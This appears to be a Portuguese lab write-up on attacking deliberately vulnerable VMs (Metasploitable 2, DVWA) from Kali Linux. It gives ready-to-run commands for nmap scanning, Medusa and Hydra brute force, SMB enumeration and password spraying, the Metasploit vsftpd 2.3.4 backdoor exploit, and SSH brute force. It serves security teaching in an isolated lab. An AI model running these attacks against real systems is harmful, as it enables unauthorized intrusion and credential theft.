# Simulação de Ataques de Força Bruta e Enumeração com Kali Linux

Este projeto demonstra o uso do **Kali Linux** e suas ferramentas em conjunto com ambientes intencionalmente vulneráveis (**Metasploitable 2** e **DVWA**) para simular e compreender diferentes cenários de ataque.

### Cenários Executados:
* Força bruta em serviço FTP;
* Automação de tentativas de login em formulário web (DVWA);
* Enumeração de usuários e *Password Spraying* em SMB.

---

## 1. Força Bruta em FTP

### Verificação de Conectividade e Varredura
Após a configuração inicial das duas máquinas virtuais (Kali Linux e Metasploitable 2) e a obtenção do IP do alvo, realiza-se um teste de conectividade para garantir que ambas se comunicam na rede.

No terminal do Kali Linux, execute:
```bash
ping -c 4 192.168.56.102
```

Com a comunicação confirmada, inicia-se a etapa de varredura e enumeração com o **Nmap** para descobrir portas abertas na rede:
```bash
nmap -v 192.168.56.102/24
```

Para identificar as versões exatas dos serviços que estão rodando nas portas encontradas, utiliza-se a flag `-sV`:
```bash
nmap -sV 192.168.56.102
```
> 📄 **Evidência / Arquivo:** [scan_service_version.txt](./evidencias/scan_service_version.txt)

### Exploração com Medusa
Confirmado que o serviço FTP está aberto, testamos a conexão direta via terminal:
```bash
ftp 192.168.56.102
```

Como não possuímos as credenciais de acesso, utilizamos a ferramenta **Medusa** para realizar um ataque de força bruta. Primeiro, criamos duas *wordlists* (uma de usuários e outra de senhas comuns):

* **Criação da lista de usuários:**
```bash
echo -e "user\nmsfadmin\nadmin\nroot\nroot123\nadmin123" > users.txt
```
> 📄 **Arquivo:** [users.txt](./evidencias/users.txt)

* **Criação da lista de senhas:**
```bash
echo -e "123456\npassword\nqwerty\nmsfadmin123\nroot\nmsfadmin\nsenha" > pass.txt
```
> 📄 **Arquivo:** [pass.txt](./evidencias/pass.txt)

* **Execução do ataque de força bruta:**
```bash
medusa -h 192.168.56.102 -U users.txt -P pass.txt -M ftp -t 6
```
> 📄 **Evidência / Arquivo:** [medusa_ftp.txt](./evidencias/medusa_ftp.txt)

---

## 2. Ataque de Força Bruta em Formulários Web (DVWA)

Ataques de força bruta também se aplicam a sistemas web, especialmente em páginas de autenticação.

1. Acesse o DVWA pelo navegador através do endereço: `http://192.168.56`.
2. Abra as ferramentas de desenvolvedor do navegador pressionando `F12` e vá até a aba **Network** (Rede).
3. Ao realizar uma tentativa de login malsucedida, intercepta-se a requisição `POST` para analisar como os parâmetros são enviados (`username`, `password` e `Login=Login`) e qual é a resposta de falha ou redirecionamento de sucesso (`index.php`).

Com esses parâmetros mapeados, utilizamos a ferramenta **Hydra** para automatizar o ataque:
```bash
hydra -L users.txt -P pass.txt 192.168.56.102 http-post-form "/dvwa/login.php:username=^USER^&password=^PASS^&Login=Login:S=index.php" -V
```
> 📄 **Evidência / Arquivo:** [hydra_dvwa_atq.txt](./evidencias/hydra_dvwa_atq.txt)

---

## 3. Ataque em Cadeia: Enumeração SMB e Password Spraying

O **Password Spraying** é uma técnica mais furtiva que a força bruta tradicional. Em vez de testar milhares de senhas em um único usuário (o que facilmente aciona bloqueios de conta), testa-se uma pequena lista de senhas muito comuns contra vários usuários simultaneamente.

### Enumeração de Usuários
Utilizamos a ferramenta **Enum4linux** no Kali Linux para interagir com o protocolo SMB e extrair informações sobre compartilhamentos, políticas e usuários válidos:
```bash
enum4linux -a 192.168.56.102
```
> 📄 **Evidência / Arquivo:** [enum4_smb.txt](./evidencias/enum4_smb.txt)

### Preparação das Listas e Ataque
A partir dos resultados obtidos na enumeração, criamos uma lista contendo apenas os usuários reais identificados no sistema alvo:
> 📄 **Arquivo:** [user_onsmb.txt](./evidencias/user_onsmb.txt)

Em seguida, criamos uma lista reduzida de senhas fracas comuns:
```bash
echo -e "msfadmin\npassword\n123456\nadmin\nroot" > pass_spray.txt
```
> 📄 **Arquivo:** [pass_spray.txt](./evidencias/pass_spray.txt)

Com ambas as listas prontas, executamos o **Medusa** direcionado ao módulo SMB (`smbnt`):
```bash
medusa -h 192.168.56.102 -U user_onsmb.txt -P pass_spray.txt -M smbnt -t 6 -v 6
```
> 📄 **Evidências / Arquivos:** [medusa_sprayatq.txt](./evidencias/medusa_sprayatq.txt) | [medusa_spray1.txt](./evidencias/medusa_spray1.txt)

---

## Conclusão

Os testes realizados demonstram como um agente mal-intencionado pode obter acesso inicial não autorizado a uma rede sem a necessidade de *malwares* sofisticados ou alto poder computacional. A combinação de **serviços expostos**, **configurações inadequadas** e **políticas de senhas fracas** já é suficiente para comprometer a segurança de um ambiente.


## Explorações Adicionais (Metasploit Framework)

### 1. Explorando falha no FTP com Metasploit

Ao fazer a varredura e identificar a versão do FTP da máquina alvo (`vsftpd 2.3.4`), podemos utilizar o **Metasploit Framework** no Kali Linux para explorar essa vulnerabilidade.

1. Inicie o Metasploit no terminal:
   ```bash
   msfconsole
   ```
2. Busque pelo módulo do serviço:
   ```bash
   search vsftpd
   ```
3. Selecione o exploit que explora o *backdoor* dessa versão:
   ```bash
   use exploit/unix/ftp/vsftpd_234_backdoor
   ```
4. Verifique as opções necessárias (alvo e máquina atacante):
   ```bash
   show options
   ```
5. Configure o IP do alvo (`RHOSTS`) e o IP do Kali (`LHOST`):
   ```bash
   set RHOSTS 192.168.56.102
   set LHOST 192.168.56.101
   ```
   *(Opcionalmente pode-se definir um payload; caso contrário, o Metasploit seleciona automaticamente o payload padrão com Meterpreter.)*
6. Execute o exploit:
   ```bash
   exploit
   ```

Após a execução, uma sessão é aberta com a máquina alvo. Para confirmar o acesso e o nível de privilégio, utilizamos:
```bash
sysinfo
getuid
```

> 📎 *Anexar prints:* [exploit_ftp.png](/evidencias/exploit_ftp.png) | [exploit_ftp1.png](/evidencias/exploit_ftp1.png) | [exploit_ftp2.png](/evidencias/exploit_ftp2.png)

---

### 2. Ataque de Força Bruta em SSH com Metasploit

1. No `msfconsole`, busque pelo módulo de login SSH:
   ```bash
   search ssh_login
   ```
2. Selecione o módulo auxiliar `auxiliary/scanner/ssh/ssh_login`, que permite realizar força bruta com wordlists:
   ```bash
   use auxiliary/scanner/ssh/ssh_login
   ```
3. Confira os parâmetros necessários com `info` ou `show options`.
4. Configure o IP do alvo e o caminho das wordlists de usuários e senhas:
   ```bash
   set RHOSTS 192.168.56.102
   set USER_FILE /home/kali/users.txt
   set PASS_FILE /home/kali/pass.txt
   ```
5. Execute o módulo:
   ```bash
   exploit
   ```

O módulo testará as combinações das wordlists e, ao encontrar credenciais válidas, exibirá o resultado e abrirá uma sessão SSH com o alvo.

6. Liste as sessões abertas e entre na sessão estabelecida:
   ```bash
   sessions
   sessions -i 1
   ```
7. Por fim, confirme que está dentro da máquina alvo:
   ```bash
   ip a
   ```

> 📎 *Anexar prints:* [metas_ssh_b.png](/evidencias/metas_ssh_b.png) | [metas_ssh_b1.png](/evidencias/metas_ssh_b1.png)
